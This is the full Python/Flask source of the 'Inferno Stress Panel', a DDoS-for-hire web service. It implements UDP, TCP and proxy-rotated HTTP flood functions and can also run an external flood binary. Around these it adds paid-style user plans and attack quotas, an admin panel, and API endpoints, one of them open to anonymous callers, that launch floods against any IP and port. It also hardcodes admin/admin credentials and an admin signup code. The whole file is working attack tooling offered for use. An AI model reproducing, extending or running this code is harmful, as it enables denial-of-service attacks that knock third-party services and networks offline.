#!/usr/bin/env python3
import os
import socket
import random
import time
import threading
import subprocess
import requests
import secrets
from datetime import datetime
from functools import wraps
from flask import Flask, render_template_string, request, redirect, url_for, flash, session, jsonify
from flask_sqlalchemy import SQLAlchemy
from werkzeug.security import generate_password_hash, check_password_hash

app = Flask(__name__)
app.secret_key = "InfernoCore"
app.config['SQLALCHEMY_DATABASE_URI'] = 'sqlite:///stresser.db'
app.config['SQLALCHEMY_TRACK_MODIFICATIONS'] = False
db = SQLAlchemy(app)

BINARY_PATH = "./soul"
USE_BINARY = os.path.exists(BINARY_PATH)

# ---------- Captcha Helper ----------
def generate_captcha():
    a = random.randint(1, 10)
    b = random.randint(1, 10)
    op = random.choice(['+', '-'])
    if op == '+':
        answer = a + b
        question = f"{a} + {b} = ?"
    else:
        if a < b:
            a, b = b, a
        answer = a - b
        question = f"{a} - {b} = ?"
    return question, answer

# ---------- Proxy Management ----------
PROXY_LIST = []
LAST_PROXY_FETCH = 0

def fetch_proxies():
    global PROXY_LIST, LAST_PROXY_FETCH
    urls = [
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
        "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
        "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt",
    ]
    new_proxies = []
    for url in urls:
        try:
            resp = requests.get(url, timeout=10)
            lines = resp.text.splitlines()
            proxies = [p.strip() for p in lines if ":" in p and p.strip()]
            if proxies:
                new_proxies.extend(proxies)
        except:
            continue
    PROXY_LIST = list(set(new_proxies))
    LAST_PROXY_FETCH = time.time()
    print(f"[+] Loaded {len(PROXY_LIST)} proxies")

def get_random_proxy():
    if not PROXY_LIST:
        fetch_proxies()
    if PROXY_LIST:
        return random.choice(PROXY_LIST)
    return None

fetch_proxies()

# ---------- Database Models ----------
class User(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    username = db.Column(db.String(80), unique=True, nullable=False)
    password = db.Column(db.String(200), nullable=False)
    plan = db.Column(db.String(20), default="Free Plan")
    expiry = db.Column(db.String(20), default="30/12/2025")
    role = db.Column(db.String(20), default="user")
    attack_limit = db.Column(db.Integer, default=5)
    attack_count = db.Column(db.Integer, default=0)
    api_key = db.Column(db.String(64), unique=True, nullable=True)
    api_requests = db.Column(db.Integer, default=0)
    created_at = db.Column(db.DateTime, default=datetime.utcnow)

class AttackLog(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    user_id = db.Column(db.Integer, db.ForeignKey('user.id'), nullable=True)
    target = db.Column(db.String(100))
    port = db.Column(db.Integer)
    duration = db.Column(db.Integer)
    method = db.Column(db.String(50))
    packets_sent = db.Column(db.Integer, default=0)
    status = db.Column(db.String(20), default='running')
    timestamp = db.Column(db.DateTime, default=datetime.utcnow)
    source = db.Column(db.String(20), default='web')
    user = db.relationship('User', backref=db.backref('attacks', lazy=True))

class ApiLog(db.Model):
    id = db.Column(db.Integer, primary_key=True)
    api_key = db.Column(db.String(64))
    endpoint = db.Column(db.String(100))
    method = db.Column(db.String(10))
    ip_address = db.Column(db.String(45))
    response_code = db.Column(db.Integer)
    timestamp = db.Column(db.DateTime, default=datetime.utcnow)

with app.app_context():
    db.create_all()
    if not User.query.filter_by(username='admin').first():
        admin = User(
            username='admin',
            password=generate_password_hash('admin'),
            role='admin',
            plan='Admin Plan',
            expiry='Never',
            attack_limit=0,
            attack_count=0,
            api_key=secrets.token_urlsafe(32)
        )
        db.session.add(admin)
        db.session.commit()

# ---------- API Key Helper ----------
def generate_api_key():
    return secrets.token_urlsafe(32)

def get_user_by_api_key(api_key):
    return User.query.filter_by(api_key=api_key).first()

# ---------- Rate Limiting ----------
api_rate_limit = {}
RATE_LIMIT_SECONDS = 10

def check_api_rate_limit(api_key):
    now = time.time()
    if api_key in api_rate_limit:
        if now - api_rate_limit[api_key] < RATE_LIMIT_SECONDS:
            return False
    api_rate_limit[api_key] = now
    return True

# ---------- Python Attack Engine ----------
class PythonStresser:
    def __init__(self, target, port, duration, method):
        self.target = target
        self.port = port
        self.duration = duration
        self.method = method
        self.end_time = time.time() + duration
        self.packets = 0

    def udp_flood(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 2**20)
        payload = random.randbytes(1024)
        while time.time() < self.end_time:
            sock.sendto(payload, (self.target, self.port))
            self.packets += 1
        sock.close()

    def tcp_syn_flood(self):
        while time.time() < self.end_time:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.5)
                sock.connect_ex((self.target, self.port))
                sock.close()
                self.packets += 1
            except:
                pass

    def http_flood(self):
        url = f"http://{self.target}:{self.port}"
        headers = {"User-Agent": "Mozilla/5.0"}
        while time.time() < self.end_time:
            proxy = get_random_proxy()
            proxies = {"http": f"http://{proxy}", "https": f"http://{proxy}"} if proxy else None
            try:
                requests.get(url, headers=headers, proxies=proxies, timeout=3)
                self.packets += 1
            except:
                pass

    def run(self):
        if self.method == "UDP":
            self.udp_flood()
        elif self.method == "TCP":
            self.tcp_syn_flood()
        elif self.method == "HTTP":
            self.http_flood()
        else:
            self.udp_flood()

# ---------- Attack Executor ----------
def run_attack(user_id, target, port, duration, method, source='web'):
    with app.app_context():
        if user_id:
            log = AttackLog(user_id=user_id, target=target, port=port, duration=duration, method=method, source=source)
            db.session.add(log)
            db.session.commit()
            log_id = log.id
            user = User.query.get(user_id)
            if user and user.role != 'admin':
                user.attack_count += 1
                db.session.commit()
        else:
            log = AttackLog(target=target, port=port, duration=duration, method=method, source=source)
            db.session.add(log)
            db.session.commit()
            log_id = log.id

    if USE_BINARY:
        try:
            cmd = [BINARY_PATH, target, str(port), str(duration)]
            subprocess.run(cmd, timeout=duration+5, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            packets = duration * 150000
            status = 'completed'
        except Exception:
            status = 'failed'
            packets = 0
    else:
        stresser = PythonStresser(target, port, duration, method)
        stresser.run()
        packets = stresser.packets
        status = 'completed'

    with app.app_context():
        log = AttackLog.query.get(log_id)
        if log:
            log.packets_sent = packets
            log.status = status
            db.session.commit()

# ---------- Flask Routes ----------
@app.route('/')
def dashboard():
    if 'user_id' not in session:
        return redirect(url_for('login'))
    user = User.query.get(session['user_id'])
    if not user:
        session.clear()
        return redirect(url_for('login'))

    if user.role == 'admin':
        logs = AttackLog.query.order_by(AttackLog.timestamp.desc()).limit(50).all()
        users = User.query.all()
        api_logs = ApiLog.query.order_by(ApiLog.timestamp.desc()).limit(30).all()
    else:
        logs = AttackLog.query.filter_by(user_id=user.id).order_by(AttackLog.timestamp.desc()).limit(15).all()
        users = []
        api_logs = []

    remaining = None if user.role == 'admin' else max(0, user.attack_limit - user.attack_count)
    return render_template_string(DASHBOARD_HTML, user=user, logs=logs, users=users, api_logs=api_logs, remaining=remaining)

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        username = request.form['username']
        password = request.form['password']
        captcha_answer = request.form.get('captcha')
        expected_answer = session.get('captcha_answer')
        if not captcha_answer or not expected_answer or str(captcha_answer) != str(expected_answer):
            flash('Invalid captcha. Please try again.', 'danger')
            q, a = generate_captcha()
            session['captcha_question'] = q
            session['captcha_answer'] = a
            return render_template_string(LOGIN_HTML, captcha_question=q)
        user = User.query.filter_by(username=username).first()
        if user and check_password_hash(user.password, password):
            session['user_id'] = user.id
            session['username'] = user.username
            session['role'] = user.role
            flash('Logged in!', 'success')
            return redirect(url_for('dashboard'))
        flash('Invalid credentials', 'danger')
    q, a = generate_captcha()
    session['captcha_question'] = q
    session['captcha_answer'] = a
    return render_template_string(LOGIN_HTML, captcha_question=q)

@app.route('/signup', methods=['GET', 'POST'])
def signup():
    if request.method == 'POST':
        username = request.form['username']
        password = request.form['password']
        confirm = request.form['confirm']
        admin_code = request.form.get('admin_code', '')
        captcha_answer = request.form.get('captcha')
        expected_answer = session.get('captcha_answer')
        if not captcha_answer or not expected_answer or str(captcha_answer) != str(expected_answer):
            flash('Invalid captcha. Please try again.', 'danger')
            q, a = generate_captcha()
            session['captcha_question'] = q
            session['captcha_answer'] = a
            return render_template_string(SIGNUP_HTML, captcha_question=q)
        if not username or not password:
            flash('Username and password required', 'danger')
        elif password != confirm:
            flash('Passwords do not match', 'danger')
        elif User.query.filter_by(username=username).first():
            flash('Username already exists', 'danger')
        else:
            role = 'admin' if admin_code == 'KvnAdmin' else 'user'
            attack_limit = 0 if role == 'admin' else 5
            api_key = generate_api_key()
            user = User(
                username=username,
                password=generate_password_hash(password),
                role=role,
                attack_limit=attack_limit,
                api_key=api_key
            )
            db.session.add(user)
            db.session.commit()
            session['user_id'] = user.id
            session['username'] = user.username
            session['role'] = user.role
            flash(f'Account created! Your API key: {api_key}', 'success')
            return redirect(url_for('dashboard'))
    q, a = generate_captcha()
    session['captcha_question'] = q
    session['captcha_answer'] = a
    return render_template_string(SIGNUP_HTML, captcha_question=q)

@app.route('/regenerate_api_key', methods=['POST'])
def regenerate_api_key():
    if 'user_id' not in session:
        return jsonify({'status': 'error', 'message': 'Not logged in'})
    user = User.query.get(session['user_id'])
    if not user:
        return jsonify({'status': 'error', 'message': 'User not found'})
    new_key = generate_api_key()
    user.api_key = new_key
    db.session.commit()
    flash(f'API key regenerated: {new_key}', 'success')
    return redirect(url_for('dashboard'))

@app.route('/launch', methods=['POST'])
def launch():
    if 'user_id' not in session:
        return jsonify({'status': 'error', 'message': 'Not logged in'})
    user = User.query.get(session['user_id'])
    if not user:
        return jsonify({'status': 'error', 'message': 'User not found'})

    target = request.form.get('host')
    port = request.form.get('port')
    duration = request.form.get('time')
    method = request.form.get('method', 'UDP')

    if not target or not port or not duration:
        return jsonify({'status': 'error', 'message': 'Missing parameters'})

    if user.role != 'admin' and user.attack_count >= user.attack_limit:
        return jsonify({'status': 'error', 'message': f'Attack limit reached! ({user.attack_count}/{user.attack_limit})'})

    try:
        port = int(port)
        duration = int(duration)
        if port < 1 or port > 65535:
            raise ValueError
        if duration > 300 and user.role != 'admin':
            return jsonify({'status': 'error', 'message': 'Max duration 300s for non-admin'})
    except:
        return jsonify({'status': 'error', 'message': 'Invalid port or duration'})

    thread = threading.Thread(target=run_attack, args=(user.id, target, port, duration, method, 'web'))
    thread.daemon = True
    thread.start()

    remaining = user.attack_limit - user.attack_count if user.role != 'admin' else 'Unlimited'
    return jsonify({'status': 'success', 'message': f'🚀 Attack launched on {target}:{port} ({method}) for {duration}s. Remaining: {remaining}'})

# ---------- API Routes ----------
@app.route('/attack', methods=['GET'])
def api_attack_get():
    """GET endpoint for launching attacks (as shown in screenshots)."""
    ip = request.args.get('ip')
    port = request.args.get('port')
    time_param = request.args.get('time')
    method = request.args.get('method', 'UDP').upper()

    if not ip or not port or not time_param:
        return jsonify({
            "status": "error",
            "message": "Missing parameters: ip, port, and time are required"
        }), 400

    try:
        port = int(port)
        duration = int(time_param)
        if port < 1 or port > 65535:
            raise ValueError
        if duration < 1 or duration > 300:
            return jsonify({
                "status": "error",
                "message": "Duration must be between 1 and 300 seconds"
            }), 400
    except ValueError:
        return jsonify({"status": "error", "message": "Invalid port or duration"}), 400

    # Optional: API key authentication via header or query parameter
    api_key = request.headers.get('X-API-Key') or request.args.get('api_key')
    user = None
    if api_key:
        user = get_user_by_api_key(api_key)
        if not user:
            return jsonify({"status": "error", "message": "Invalid API key"}), 401
        # Rate limiting
        if not check_api_rate_limit(api_key):
            return jsonify({
                "status": "error",
                "message": f"Rate limit: please wait {RATE_LIMIT_SECONDS} seconds between attacks"
            }), 429
        # Check attack limit
        if user.role != 'admin' and user.attack_count >= user.attack_limit:
            return jsonify({
                "status": "error",
                "message": f"Attack limit reached ({user.attack_count}/{user.attack_limit})"
            }), 403
        user_id = user.id
    else:
        # If no API key, allow limited attacks (or reject)
        # For public API, you might want to require a key.
        # Here we allow but with a default limit (optional)
        user_id = None
        # You can add a separate rate limit for anonymous users
        # For now, we'll allow but track in logs.

    # Generate attack ID
    import time as t
    attack_id = f"live_{int(t.time())}_{random.randint(1000, 9999)}"

    # Launch attack in background
    thread = threading.Thread(target=run_attack, args=(user_id, ip, port, duration, method, 'api'))
    thread.daemon = True
    thread.start()

    # Log API request (if API key provided)
    if api_key:
        api_log = ApiLog(
            api_key=api_key,
            endpoint='/attack',
            method='GET',
            ip_address=request.remote_addr,
            response_code=200
        )
        db.session.add(api_log)
        db.session.commit()
        if user:
            user.api_requests += 1
            db.session.commit()

    # Return response exactly as in screenshot
    return jsonify({
        "status": "started",
        "message": f"ATTACK STARTED! {ip}:{port} x{duration}s LIVE",
        "attack_id": attack_id,
        "target": f"{ip}:{port}",
        "duration": duration,
        "method": method,
        "timestamp": int(t.time())
    }), 200

@app.route('/api/attack', methods=['POST'])
def api_attack_post():
    """POST endpoint for JSON attacks (legacy)."""
    data = request.get_json()
    if not data:
        return jsonify({'status': 'error', 'message': 'Invalid JSON'}), 400

    api_key = data.get('api_key')
    target = data.get('target')
    port = data.get('port')
    duration = data.get('duration')
    method = data.get('method', 'UDP')

    if not api_key or not target or not port or not duration:
        return jsonify({'status': 'error', 'message': 'Missing parameters'}), 400

    user = get_user_by_api_key(api_key)
    if not user:
        return jsonify({'status': 'error', 'message': 'Invalid API key'}), 401

    if not check_api_rate_limit(api_key):
        return jsonify({'status': 'error', 'message': f'Rate limit: {RATE_LIMIT_SECONDS}s'}), 429

    try:
        port = int(port)
        duration = int(duration)
        if port < 1 or port > 65535 or duration < 1 or duration > 300:
            raise ValueError
    except:
        return jsonify({'status': 'error', 'message': 'Invalid port or duration'}), 400

    if user.role != 'admin' and user.attack_count >= user.attack_limit:
        return jsonify({'status': 'error', 'message': 'Attack limit reached'}), 403

    thread = threading.Thread(target=run_attack, args=(user.id, target, port, duration, method, 'api'))
    thread.daemon = True
    thread.start()

    api_log = ApiLog(api_key=api_key, endpoint='/api/attack', method='POST', ip_address=request.remote_addr, response_code=200)
    db.session.add(api_log)
    db.session.commit()
    user.api_requests += 1
    db.session.commit()

    remaining = user.attack_limit - user.attack_count if user.role != 'admin' else 'Unlimited'
    return jsonify({
        'status': 'success',
        'message': f'Attack launched on {target}:{port} ({method}) for {duration}s',
        'remaining_attacks': remaining
    }), 200

@app.route('/health', methods=['GET'])
def health_check():
    return jsonify({
        "status": "ok",
        "timestamp": int(time.time())
    }), 200

@app.route('/info', methods=['GET'])
def api_info():
    api_key = request.headers.get('X-API-Key') or request.args.get('api_key')
    if not api_key:
        return jsonify({"status": "error", "message": "API key required"}), 401
    user = get_user_by_api_key(api_key)
    if not user:
        return jsonify({"status": "error", "message": "Invalid API key"}), 401
    return jsonify({
        "username": user.username,
        "role": user.role,
        "attacks_used": user.attack_count,
        "attack_limit": user.attack_limit if user.role != 'admin' else "unlimited",
        "api_requests": user.api_requests
    }), 200

@app.route('/admin/users/<int:user_id>/regenerate_api', methods=['POST'])
def admin_regenerate_api(user_id):
    if 'user_id' not in session or session.get('role') != 'admin':
        return jsonify({'status': 'error', 'message': 'Unauthorized'}), 403
    user = User.query.get(user_id)
    if not user:
        return jsonify({'status': 'error', 'message': 'User not found'}), 404
    new_key = generate_api_key()
    user.api_key = new_key
    db.session.commit()
    return jsonify({'status': 'success', 'api_key': new_key})

@app.route('/admin/users/<int:user_id>', methods=['POST'])
def admin_manage_user(user_id):
    if 'user_id' not in session or session.get('role') != 'admin':
        return jsonify({'status': 'error', 'message': 'Unauthorized'}), 403
    user = User.query.get(user_id)
    if not user:
        return jsonify({'status': 'error', 'message': 'User not found'}), 404
    action = request.form.get('action')
    if action == 'delete':
        if user.username == session['username']:
            return jsonify({'status': 'error', 'message': 'Cannot delete yourself'})
        db.session.delete(user)
        db.session.commit()
        return jsonify({'status': 'success', 'message': 'User deleted'})
    elif action == 'reset_password':
        new_pass = request.form.get('new_password')
        if not new_pass or len(new_pass) < 4:
            return jsonify({'status': 'error', 'message': 'Password must be at least 4 chars'})
        user.password = generate_password_hash(new_pass)
        db.session.commit()
        return jsonify({'status': 'success', 'message': 'Password reset'})
    elif action == 'set_limit':
        limit = request.form.get('limit')
        try:
            limit = int(limit)
            if limit < 0:
                limit = 0
            user.attack_limit = limit
            db.session.commit()
            return jsonify({'status': 'success', 'message': f'Attack limit set to {limit}'})
        except:
            return jsonify({'status': 'error', 'message': 'Invalid number'})
    return jsonify({'status': 'error', 'message': 'Invalid action'})

@app.route('/logout')
def logout():
    session.clear()
    return redirect(url_for('login'))

# ---------- HTML Templates (condensed) ----------
DASHBOARD_HTML = '''
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Inferno Stress Panel</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    <style>
        *{margin:0;padding:0;box-sizing:border-box;}
        body{background:#0a0e1a;color:#eef5ff;font-family:'Inter',sans-serif;overflow-x:hidden;}
        .particle{position:fixed;width:4px;height:4px;background:#0ff;border-radius:50%;opacity:0;animation:float 12s infinite linear;pointer-events:none;z-index:0;}
        @keyframes float{0%{transform:translateY(100vh);opacity:0;}10%{opacity:0.6;}90%{opacity:0.6;}100%{transform:translateY(-20vh);opacity:0;}}
        .sidebar{position:fixed;left:0;top:0;width:270px;height:100%;background:rgba(5,10,20,0.95);backdrop-filter:blur(12px);border-right:1px solid rgba(0,255,136,0.2);padding:30px 20px;z-index:10;}
        .main{margin-left:270px;padding:30px;position:relative;z-index:2;}
        .glass-card{background:rgba(15,25,45,0.55);backdrop-filter:blur(8px);border-radius:32px;border:1px solid rgba(0,255,136,0.2);padding:25px;margin-bottom:25px;transition:0.3s;}
        .glass-card:hover{border-color:rgba(0,255,136,0.5);transform:translateY(-2px);}
        .btn-neon{background:linear-gradient(90deg,#00b377,#00cc88);border:none;padding:12px 24px;border-radius:40px;font-weight:bold;cursor:pointer;transition:0.2s;}
        .btn-neon:hover{transform:scale(1.02);box-shadow:0 0 15px #00ff88;}
        input,select{background:#1f2937;border:1px solid #374151;border-radius:16px;padding:12px 16px;color:white;width:100%;}
        input:focus,select:focus{outline:none;border-color:#00ff88;box-shadow:0 0 8px #00ff88;}
        table{width:100%;border-collapse:collapse;}
        th,td{padding:12px;text-align:left;border-bottom:1px solid rgba(255,255,255,0.1);}
        th{color:#00ffaa;}
        .status-badge{padding:4px 12px;border-radius:40px;font-size:12px;}
        .status-running{background:#ffaa00;color:#000;}
        .status-completed{background:#00aa44;color:#fff;}
        @media(max-width:800px){.sidebar{display:none;}.main{margin-left:0;}}
        a{color:#00ffaa;text-decoration:none;}
        .api-key-box{background:#0d1117;padding:10px;border-radius:10px;font-family:monospace;word-break:break-all;}
    </style>
</head>
<body>
<div id="particles"></div>
<script>
    for(let i=0;i<80;i++){
        let p=document.createElement('div');
        p.className='particle';
        p.style.left=Math.random()*100+'%';
        p.style.animationDelay=Math.random()*20+'s';
        p.style.animationDuration=8+Math.random()*12+'s';
        document.body.appendChild(p);
    }
</script>
<div class="sidebar">
    <div class="text-center mb-4"><h2 class="text-danger">🔥 INFERNO</h2></div>
    <nav>
        <a href="/" class="d-block text-white mb-3"><i class="fas fa-tachometer-alt me-2"></i> Dashboard</a>
        <a href="/logout" class="d-block text-white"><i class="fas fa-sign-out-alt me-2"></i> Logout</a>
    </nav>
    <div class="mt-5 pt-3 border-top">
        <p><i class="fas fa-user"></i> {{ user.username }}</p>
        <p><i class="fas fa-gem"></i> {{ user.plan }}</p>
        <p><i class="far fa-calendar-alt"></i> Expires: {{ user.expiry }}</p>
        {% if user.role == 'admin' %}
            <p class="text-danger"><i class="fas fa-crown"></i> Admin (Unlimited)</p>
        {% else %}
            <p><i class="fas fa-bomb"></i> Attacks left: {{ remaining }}</p>
        {% endif %}
        <hr>
        <p><i class="fas fa-key"></i> API Key:</p>
        <div class="api-key-box">{{ user.api_key }}</div>
        <form method="POST" action="/regenerate_api_key" class="mt-2">
            <button type="submit" class="btn btn-sm btn-warning">Regenerate API Key</button>
        </form>
        <p class="small mt-2"><i class="fas fa-info-circle"></i> Use API: GET /attack?ip=1.2.3.4&port=80&time=60&method=UDP</p>
    </div>
</div>
<div class="main">
    <div class="glass-card">
        <h3 class="mb-3"><i class="fas fa-rocket"></i> Launch Attack</h3>
        <form id="attackForm">
            <div class="row">
                <div class="col-md-3 mb-3"><input type="text" name="host" placeholder="Target IP" required></div>
                <div class="col-md-2 mb-3"><input type="number" name="port" placeholder="Port" required></div>
                <div class="col-md-2 mb-3"><input type="number" name="time" placeholder="Duration (sec)" value="60" required></div>
                <div class="col-md-3 mb-3">
                    <select name="method">
                        <option value="UDP">UDP Flood 🔥🔥🔥🔥🔥</option>
                        <option value="TCP">TCP SYN Flood 🔥🔥🔥🔥</option>
                        <option value="HTTP">HTTP GET Flood (with proxies) 🔥🔥🔥</option>
                    </select>
                </div>
                <div class="col-md-2 mb-3"><button type="submit" class="btn-neon w-100">💥 LAUNCH</button></div>
            </div>
        </form>
        <div id="attackResult" class="mt-3 text-center"></div>
    </div>
    <div class="glass-card">
        <h3><i class="fas fa-chart-line"></i> Recent Attacks</h3>
        <div class="table-responsive">
            <table class="table">
                <thead><tr><th>Target</th><th>Port</th><th>Duration</th><th>Method</th><th>Packets</th><th>Status</th><th>Source</th><th>Time</th></tr></thead>
                <tbody>
                    {% for log in logs %}
                    <tr>
                        <td>{{ log.target }}</td><td>{{ log.port }}</td><td>{{ log.duration }}s</td>
                        <td>{{ log.method }}</td><td>{{ log.packets_sent }}</td>
                        <td><span class="status-badge status-{{ log.status }}">{{ log.status }}</span></td>
                        <td>{{ log.source }}</td><td>{{ log.timestamp.strftime('%H:%M:%S') }}</td>
                    </tr>
                    {% endfor %}
                </tbody>
            </table>
        </div>
    </div>
    {% if user.role == 'admin' %}
    <div class="glass-card">
        <h3><i class="fas fa-users-cog"></i> Admin Panel – User Management</h3>
        <div class="table-responsive">
            <table class="table">
                <thead><tr><th>ID</th><th>Username</th><th>Role</th><th>Attacks Left</th><th>API Key</th><th>Actions</th></tr></thead>
                <tbody>
                    {% for u in users %}
                    <tr id="user-{{ u.id }}">
                        <td>{{ u.id }}</td><td>{{ u.username }}</td><td>{{ u.role }}</td>
                        <td><input type="number" id="limit-{{ u.id }}" value="{{ u.attack_limit }}" style="width:80px"></td>
                        <td><code style="font-size:10px;">{{ u.api_key[:16] }}...</code></td>
                        <td>
                            <button class="btn btn-sm btn-primary" onclick="setLimit({{ u.id }})">Set</button>
                            <button class="btn btn-sm btn-info" onclick="regenerateApi({{ u.id }})">New API</button>
                            <button class="btn btn-sm btn-danger" onclick="deleteUser({{ u.id }}, '{{ u.username }}')" {% if u.username == user.username %}disabled{% endif %}>Del</button>
                            <button class="btn btn-sm btn-warning" onclick="resetPass({{ u.id }})">Reset</button>
                         </td>
                     </tr>
                    {% endfor %}
                </tbody>
            </table>
        </div>
    </div>
    <div class="glass-card">
        <h3><i class="fas fa-history"></i> API Request Logs</h3>
        <div class="table-responsive">
            <table class="table">
                <thead><tr><th>API Key</th><th>Endpoint</th><th>IP</th><th>Response</th><th>Time</th></tr></thead>
                <tbody>
                    {% for log in api_logs %}
                    <tr>
                        <td><code>{{ log.api_key[:12] }}...</code></td><td>{{ log.endpoint }}</td>
                        <td>{{ log.ip_address }}</td><td>{{ log.response_code }}</td>
                        <td>{{ log.timestamp.strftime('%H:%M:%S') }}</td>
                    </tr>
                    {% endfor %}
                </tbody>
            </table>
        </div>
    </div>
    {% endif %}
</div>
<script src="https://code.jquery.com/jquery-3.6.0.min.js"></script>
<script>
    $('#attackForm').submit(function(e){
        e.preventDefault();
        $.post('/launch', $(this).serialize(), function(data){
            if(data.status === 'success') {
                $('#attackResult').html('<div class="alert alert-success">'+data.message+'</div>');
                setTimeout(() => location.reload(), 2000);
            } else {
                $('#attackResult').html('<div class="alert alert-danger">'+data.message+'</div>');
            }
        });
    });
    function setLimit(uid){ let limit=$('#limit-'+uid).val(); $.post('/admin/users/'+uid,{action:'set_limit',limit:limit},function(d){ alert(d.message); if(d.status==='success') location.reload(); }); }
    function deleteUser(uid,name){ if(confirm('Delete '+name+'?')) $.post('/admin/users/'+uid,{action:'delete'},function(d){ alert(d.message); if(d.status==='success') location.reload(); }); }
    function resetPass(uid){ let pass=prompt('New password:'); if(pass && pass.length>=4) $.post('/admin/users/'+uid,{action:'reset_password',new_password:pass},function(d){ alert(d.message); }); }
    function regenerateApi(uid){ if(confirm('Regenerate API key for this user?')) $.post('/admin/users/'+uid+'/regenerate_api',function(d){ if(d.status==='success') alert('New API key: '+d.api_key); else alert('Error'); location.reload(); }); }
</script>
</body>
</html>
'''

LOGIN_HTML = '''
<!DOCTYPE html>
<html>
<head><title>Login - Inferno</title><link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet"></head>
<body style="background:#0a0e1a; color:white; display:flex; justify-content:center; align-items:center; height:100vh;">
<div class="card p-4" style="width:400px; background:#111827; border-radius:30px;">
    <h3 class="text-center text-danger">🔥 INFERNO</h3>
    {% with messages = get_flashed_messages(with_categories=true) %}
        {% for cat, msg in messages %}<div class="alert alert-{{ cat }}">{{ msg }}</div>{% endfor %}
    {% endwith %}
    <form method="POST">
        <input type="text" name="username" class="form-control mb-3" placeholder="Username">
        <input type="password" name="password" class="form-control mb-3" placeholder="Password">
        <div class="mb-3">
            <label class="form-label">Captcha: {{ captcha_question }}</label>
            <input type="text" name="captcha" class="form-control" placeholder="Your answer" required>
        </div>
        <button type="submit" class="btn btn-danger w-100">Login</button>
    </form>
    <p class="mt-3 text-center">No account? <a href="/signup">Sign up</a></p>
</div>
</body>
</html>
'''

SIGNUP_HTML = '''
<!DOCTYPE html>
<html>
<head><title>Signup - Inferno</title><link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet"></head>
<body style="background:#0a0e1a; color:white; display:flex; justify-content:center; align-items:center; height:100vh;">
<div class="card p-4" style="width:450px; background:#111827; border-radius:30px;">
    <h3 class="text-center text-danger">🔥 Register</h3>
    {% with messages = get_flashed_messages(with_categories=true) %}
        {% for cat, msg in messages %}<div class="alert alert-{{ cat }}">{{ msg }}</div>{% endfor %}
    {% endwith %}
    <form method="POST">
        <input type="text" name="username" class="form-control mb-3" placeholder="Username">
        <input type="password" name="password" class="form-control mb-3" placeholder="Password">
        <input type="password" name="confirm" class="form-control mb-3" placeholder="Confirm Password">
        <input type="text" name="admin_code" class="form-control mb-3" placeholder="Admin code (optional)">
        <div class="mb-3">
            <label class="form-label">Captcha: {{ captcha_question }}</label>
            <input type="text" name="captcha" class="form-control" placeholder="Your answer" required>
        </div>
        <button type="submit" class="btn btn-danger w-100">Sign Up</button>
    </form>
    <p class="mt-3 text-center">Already have an account? <a href="/login">Login</a></p>
</div>
</body>
</html>
'''

if __name__ == '__main__':
    print("="*60)
    print("🔥 INFERNO STRESS PANEL WITH API 🔥")
    print("="*60)
    print(f"Binary available: {'YES (ultra fast)' if USE_BINARY else 'NO (Python fallback)'}")
    print(f"Proxies loaded: {len(PROXY_LIST)}")
    print("Admin login: admin / admin")
    print("Admin signup code: KvnAdmin")
    print("API endpoints:")
    print("  GET /attack?ip=IP&port=PORT&time=SECONDS&method=UDP")
    print("  GET /health")
    print("  GET /info (requires X-API-Key header)")
    print("  POST /api/attack (JSON)")
    print("Panel running on http://0.0.0.0:8080")
    print("="*60)
    app.run(host='0.0.0.0', port=8080, debug=False, threaded=True)